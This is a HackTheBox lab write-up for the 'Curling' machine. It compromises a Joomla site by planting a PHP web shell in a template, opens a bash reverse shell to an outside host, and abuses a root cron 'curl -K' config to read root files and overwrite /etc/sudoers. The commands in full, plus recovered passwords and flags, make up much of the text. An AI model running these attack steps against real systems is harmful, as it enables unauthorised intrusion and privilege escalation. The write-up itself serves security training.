# <div align="center">[Curling - HackTheBox writeup](https://app.hackthebox.com/machines/Curling)</div>

<div align="center">Finding a base64 secret in the page source to log into Joomla, planting a PHP web shell in the template for a reverse shell, unpacking a nested password backup to SSH as the user, and abusing a root cron curl config to read and write files as root.</div>

<div align="center"> <img alt="Difficulty: Easy" src="https://img.shields.io/badge/Difficulty-Easy-brightgreen" /> <img alt="OS: Linux" src="https://img.shields.io/badge/OS-Linux-blue" /> </div>

## Introduction

**Curling** is an Easy Linux machine running a **Joomla** CMS. I started with some light source-code enumeration that leaked a password, used it to log into the Joomla admin panel, and dropped a PHP web shell into the template for a reverse shell. From there I unpacked a nested `password_backup` file to recover the user password, then abused a root **cron job** that runs `curl -K` on a file I control to read and write arbitrary files as root.

## Enumeration

I began with an Nmap default-script and version scan.

```
nmap -sC -sV -oA nmap/curling 10.10.10.150
```

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
|_http-generator: Joomla! - Open Source Content Management
|_http-title: Home
```

Only two ports are open: SSH on 22 and HTTP on 80. Nmap already tells me the site is running Joomla.

I browsed to the website (the title is "CewlCurlingSite!") and generated a custom wordlist by crawling it with cewl, since the name is a strong hint.

```
cewl -w cewl.out 10.10.10.150
```

## Reviewing the Source

Looking through the page source confirmed Joomla and leaked a couple of usernames.

```
<dd class="createdby" itemprop="author">Written by <span itemprop="name">Super User</span></dd>
```

```
<p>Hey this is the first post on this amazing website! Stay tuned for more amazing content! curling2018 for the win!</p>
<p>- Floris</p>
```

So I have two candidate users, `Super User` and `Floris`. At the bottom of the HTML there is also a comment pointing at a file.

```
</body>
      <!-- secret.txt -->
</html>
```

Reading `secret.txt` gives a string that is clearly base64 (its length is divisible by 4).

```
Q3VybGluZzIwMTgh
```

Decoding it reveals a password.

```
echo 'Q3VybGluZzIwMTgh' | base64 -d
Curling2018!
```

## Enumerating Joomla

I ran joomscan to confirm the version and find the admin panel.

```
joomscan -ec -url 10.10.10.150 | tee joomscan.out
```

```
[+] Detecting Joomla Version
[++] Joomla 3.8.8

[+] admin finder
[++] Admin page : http://10.10.10.150/administrator/
```

I now have a password (`Curling2018!`) but I still need the right username. I used wfuzz with the cewl wordlist against the login, keeping the known password fixed, to find which username is valid.

```
wfuzz -w cewl.out -c -d 'username=FUZZ&passwd=Curling2018%21&option=com_login&task=login' -b '<session-cookie>' http://10.10.10.150/administrator/index.php
```

```
000000187:   303   0 L   0 W   0 Ch   "Floris"
```

`Floris` is the valid account, so I logged into the Joomla admin panel.

```
http://10.10.10.150/administrator/index.php
Floris
Curling2018!
```

## Foothold

With admin access I edited the Protostar template to get code execution. Under Extensions > Templates > Templates > Protostar Details and Files, I edited the template PHP and added a simple command handler.

```
system($_REQUEST['pwn']);
```

That gives me RCE as `www-data`.

```
http://10.10.10.150/templates/protostar/index.php?pwn=id
# uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

I started a listener and fired a reverse shell.

```
nc -lvnp 9001
```

```
bash -c 'bash -i >& /dev/tcp/10.10.14.2/9001 0>&1'
```

```
www-data@curling:/var/www/html/templates/protostar$
```

I upgraded the shell to a proper TTY.

```
python3 -c 'import pty;pty.spawn("/bin/bash")'
export TERM=xterm
```

## Lateral Movement

In `/home/floris` there is a world-readable `password_backup` file.

```
cat password_backup
```

```
00000000: 425a 6839 3141 5926 5359 819b bb48 0000  BZh91AY&SY...H..
```

The hexdump header `425a 68` is bzip2, so this is a packed backup. I rebuilt the binary and peeled off each compression layer in turn.

```
xxd -r password_backup > 1
bzcat 1 > 2
zcat 2 > 3
bzcat 3 > 4
tar -xf 4
cat password.txt
```

```
5d<wdCbdZu)|hChXll
```

That is the SSH password for `floris`.

```
ssh floris@10.10.10.150
5d<wdCbdZu)|hChXll
```

```
cat user.txt
65dd1df0713b40d88ead98cf11b8530b
```

## Privilege Escalation

In `/home/floris/admin-area` there are two root-owned files, `input` and `report`, whose timestamps update every minute. That points at a cron job. Running pspy confirms root runs the following every minute.

```
* * * * * curl -K /home/floris/admin-area/input -o /home/floris/admin-area/report
```

The key detail is `curl -K`, which tells curl to read its options from a config file, and that config file is `input`, which `floris` can write. By controlling the curl options I control what root reads and where it writes. First I confirmed I could read root-only files by pointing the `url` at them.

```
echo 'url = "file:///root/root.txt"' > input
watch -n 1 cat report
```

```
82c198ab6fc5365fdc6da2ee5c26064a
```

To get a full root shell I used the same trick to make root overwrite a file of my choosing. A curl config supports both `url` and `output`, so I had root download my own sudoers file over the real one.

```
url = "http://10.10.14.2/sudoers"
output = "/etc/sudoers"
```

I served a sudoers file that grants `floris` full sudo, waited for the cron to pull it, and then became root.

```
sudo su -
root@curling:~#
```
